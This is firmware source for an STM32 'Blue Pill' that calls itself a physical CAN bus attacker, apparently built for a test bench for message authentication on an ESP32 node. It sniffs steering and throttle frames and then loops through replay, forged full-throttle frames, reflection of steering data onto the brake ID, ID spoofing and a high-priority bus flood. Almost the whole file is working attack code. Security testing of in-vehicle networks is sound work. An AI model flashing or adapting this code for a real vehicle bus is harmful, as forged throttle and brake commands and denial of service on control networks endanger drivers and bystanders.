#include <Arduino.h>
#include <stm32f1xx.h>
#include <string.h>

/* =========================================================================
 * NODE 2: STM32 BLUE PILL — BLACK-BOX PHYSICAL CAN BUS ATTACKER
 * - Hardware: STM32F103C8T6 bxCAN remapped to PB8 (CAN_RX) / PB9 (CAN_TX)
 * - Bitrate : Exact 500 kbps (APB1 = 36 MHz, Prescaler=4, BS1=13, BS2=4)
 * - Knows ZERO secret keys! Physically sniffs live ESP32 frames off copper!
 * - PA0 open = Autonomous 5-Attack Cycle | PA0 tied to GND = Silent Sniffer
 * ========================================================================= */

#define LED_PIN   PC13   /* Active-LOW onboard blue LED */
#define PAUSE_PIN PA0    /* Connect PA0 to GND to pause attacks cleanly! */

uint8_t sniffed_steer[8]        = {0};
uint8_t sniffed_throttle_now[8] = {0};
uint8_t sniffed_throttle_old[8] = {0};
bool    has_steer               = false;
bool    has_throttle_now        = false;
bool    has_throttle_old        = false;
uint32_t throttle_sniffs        = 0;

void bxcan_init_500k_pb8_pb9() {
    /* 1. Enable AFIO, GPIOB, and CAN1 clocks */
    RCC->APB2ENR |= RCC_APB2ENR_AFIOEN | RCC_APB2ENR_IOPBEN;
    RCC->APB1ENR |= RCC_APB1ENR_CAN1EN;
    volatile uint32_t dummy = RCC->APB1ENR;
    (void)dummy;

    /* 2. Remap CAN1 from PA11/PA12 (USB pins) to PB8 (RX) / PB9 (TX) */
    AFIO->MAPR = (AFIO->MAPR & ~AFIO_MAPR_CAN_REMAP_Msk) | AFIO_MAPR_CAN_REMAP_REMAP2;

    /* 3. PB8 = Input Pull-Up (0x8), PB9 = AF Push-Pull 50 MHz (0xB) */
    GPIOB->CRH  = (GPIOB->CRH & ~0xFFu) | 0xB8u;
    GPIOB->BSRR = GPIO_BSRR_BS8; /* Pull-up on CAN_RX */

    /* 4. Enter CAN1 Init Mode */
    CAN1->MCR &= ~CAN_MCR_SLEEP;
    CAN1->MCR |= CAN_MCR_INRQ;
    uint32_t guard = 100000;
    while (!(CAN1->MSR & CAN_MSR_INAK) && --guard) {}

    /* Auto Bus-Off recovery ON */
    CAN1->MCR |= CAN_MCR_ABOM;

    /* 5. Exact 500 kbps @ 36 MHz APB1:
     * BRP=3 (div 4), TS1=12 (13 Tq), TS2=3 (4 Tq), SJW=1 (2 Tq)
     * 36,000,000 / (4 * (1 + 13 + 4)) = 500,000 bps EXACT! */
    CAN1->BTR = (1u << 24) | (3u << 20) | (12u << 16) | 3u;

    /* 6. Leave Init Mode (Enter Normal Bus Mode) */
    CAN1->MCR &= ~CAN_MCR_INRQ;
    guard = 100000;
    while ((CAN1->MSR & CAN_MSR_INAK) && --guard) {}

    /* 7. Filter Bank 0: Accept ALL Standard CAN IDs into FIFO 0 */
    CAN1->FMR  |= CAN_FMR_FINIT;
    CAN1->FA1R &= ~1u;
    CAN1->FS1R |= 1u;
    CAN1->FM1R &= ~1u;
    CAN1->FFA1R &= ~1u;
    CAN1->sFilterRegister[0].FR1 = 0x00000000u;
    CAN1->sFilterRegister[0].FR2 = 0x00000000u;
    CAN1->FA1R |= 1u;
    CAN1->FMR  &= ~CAN_FMR_FINIT;
}

bool bxcan_send(uint16_t std_id, const uint8_t data[8]) {
    uint32_t guard = 20000;
    while (!(CAN1->TSR & CAN_TSR_TME0) && --guard) {}
    if (guard == 0) return false;

    CAN1->sTxMailBox[0].TIR  = ((uint32_t)(std_id & 0x7FFu) << 21);
    CAN1->sTxMailBox[0].TDTR = 8u;
    CAN1->sTxMailBox[0].TDLR = ((uint32_t)data[0])       | ((uint32_t)data[1] << 8) |
                               ((uint32_t)data[2] << 16) | ((uint32_t)data[3] << 24);
    CAN1->sTxMailBox[0].TDHR = ((uint32_t)data[4])       | ((uint32_t)data[5] << 8) |
                               ((uint32_t)data[6] << 16) | ((uint32_t)data[7] << 24);
    CAN1->sTxMailBox[0].TIR |= CAN_TI0R_TXRQ;
    return true;
}

bool bxcan_recv(uint16_t *std_id, uint8_t data[8]) {
    if ((CAN1->RF0R & CAN_RF0R_FMP0) == 0u) return false;

    *std_id = (uint16_t)((CAN1->sFIFOMailBox[0].RIR >> 21) & 0x7FFu);
    uint32_t lo = CAN1->sFIFOMailBox[0].RDLR;
    uint32_t hi = CAN1->sFIFOMailBox[0].RDHR;
    data[0] = (uint8_t)(lo & 0xFFu);
    data[1] = (uint8_t)((lo >> 8) & 0xFFu);
    data[2] = (uint8_t)((lo >> 16) & 0xFFu);
    data[3] = (uint8_t)((lo >> 24) & 0xFFu);
    data[4] = (uint8_t)(hi & 0xFFu);
    data[5] = (uint8_t)((hi >> 8) & 0xFFu);
    data[6] = (uint8_t)((hi >> 16) & 0xFFu);
    data[7] = (uint8_t)((hi >> 24) & 0xFFu);

    CAN1->RF0R |= CAN_RF0R_RFOM0; /* Release FIFO 0 slot */
    return true;
}

void blink_fast(int times) {
    for (int i = 0; i < times; i++) {
        digitalWrite(LED_PIN, LOW);  delay(45);
        digitalWrite(LED_PIN, HIGH); delay(45);
    }
}

void sniff_bus() {
    uint16_t id;
    uint8_t data[8];
    while (bxcan_recv(&id, data)) {
        if (id == 0x100u) {
            memcpy(sniffed_steer, data, 8);
            has_steer = true;
        } else if (id == 0x101u) {
            memcpy(sniffed_throttle_now, data, 8);
            has_throttle_now = true;
            throttle_sniffs++;
            if (throttle_sniffs == 10 || (throttle_sniffs % 200 == 0)) {
                memcpy(sniffed_throttle_old, data, 8);
                has_throttle_old = true;
            }
        }
    }
}

void setup() {
    pinMode(LED_PIN, OUTPUT);
    pinMode(PAUSE_PIN, INPUT_PULLUP);
    digitalWrite(LED_PIN, HIGH); /* LED OFF */

    bxcan_init_500k_pb8_pb9();
    blink_fast(3); /* 3 quick blinks = Blue Pill Attacker Armed! */
}

void loop() {
    sniff_bus();

    /* If PA0 is jumpered to GND, stay in Silent Passive Sniffer mode! */
    if (digitalRead(PAUSE_PIN) == LOW) {
        digitalWrite(LED_PIN, HIGH);
        return;
    }

    static uint32_t last_attack_ms = 0;
    static uint8_t  attack_stage   = 0;

    if (millis() - last_attack_ms < 5000) return; /* Launch 1 physical attack every 5 seconds! */
    if (!has_throttle_now || !has_steer) return;  /* Wait until real ESP32 frames are sniffed! */
    last_attack_ms = millis();

    if (attack_stage == 0) {
        /* PHYSICAL ATTACK 1: Wire-Sniffed Immediate + Delayed Replay! */
        blink_fast(1);
        bxcan_send(0x101u, sniffed_throttle_now);
        delay(5);
        if (has_throttle_old) bxcan_send(0x101u, sniffed_throttle_old);
    } else if (attack_stage == 1) {
        /* PHYSICAL ATTACK 2: Wire-Sniffed Payload Tamper (Fake 100% Full Throttle)
         * Sends +1 (hits MAC_FAIL in Profile 1) and +0x10 (hits MAC_FAIL in Profile 3) */
        blink_fast(2);
        uint8_t bad[8];
        memcpy(bad, sniffed_throttle_now, 8);
        bad[0] = 0x03u; bad[1] = 0xE8u;
        bad[4] = (uint8_t)(sniffed_throttle_now[4] + 1u);    /* P1 delta = +1 */
        bxcan_send(0x101u, bad);
        delay(3);
        bad[4] = (uint8_t)(sniffed_throttle_now[4] + 0x10u); /* P3 upper-nibble delta = +1 */
        bxcan_send(0x101u, bad);
    } else if (attack_stage == 2) {
        /* PHYSICAL ATTACK 3: Wire-Sniffed Cross-Channel Reflection (0x100 Steer -> 0x102 Brake)! */
        blink_fast(3);
        bxcan_send(0x102u, sniffed_steer);
    } else if (attack_stage == 3) {
        /* PHYSICAL ATTACK 4: Unauthorized ECU ID Spoofing (0x200)! */
        blink_fast(4);
        uint8_t spoof[8] = {0xDE, 0xAD, 0xBE, 0xEF, 0x11, 0x22, 0x33, 0x44};
        bxcan_send(0x200u, spoof);
    } else if (attack_stage == 4) {
        /* PHYSICAL ATTACK 5: TRUE LAYER-2 PHYSICAL BUS FLOOD + ARBITRATION CONTENTION! */
        digitalWrite(LED_PIN, LOW); /* Solid LED during physical flood! */
        uint8_t flood[8] = {0x03, 0xE8, 0xFF, 0xFF, 0x00, 0xAA, 0x55, 0xCC};
        for (int i = 0; i < 120; i++) {
            flood[4] = (uint8_t)((sniffed_throttle_now[4] + i) & 0xFFu);
            bxcan_send(0x101u, flood);
            delay(1);
            if (i % 10 == 0) {
                /* High-priority ID 0x000 physically competes in CAN Layer-2 arbitration! */
                bxcan_send(0x000u, flood);
            }
        }
        digitalWrite(LED_PIN, HIGH);
    }

    attack_stage = (attack_stage + 1) % 5;
}
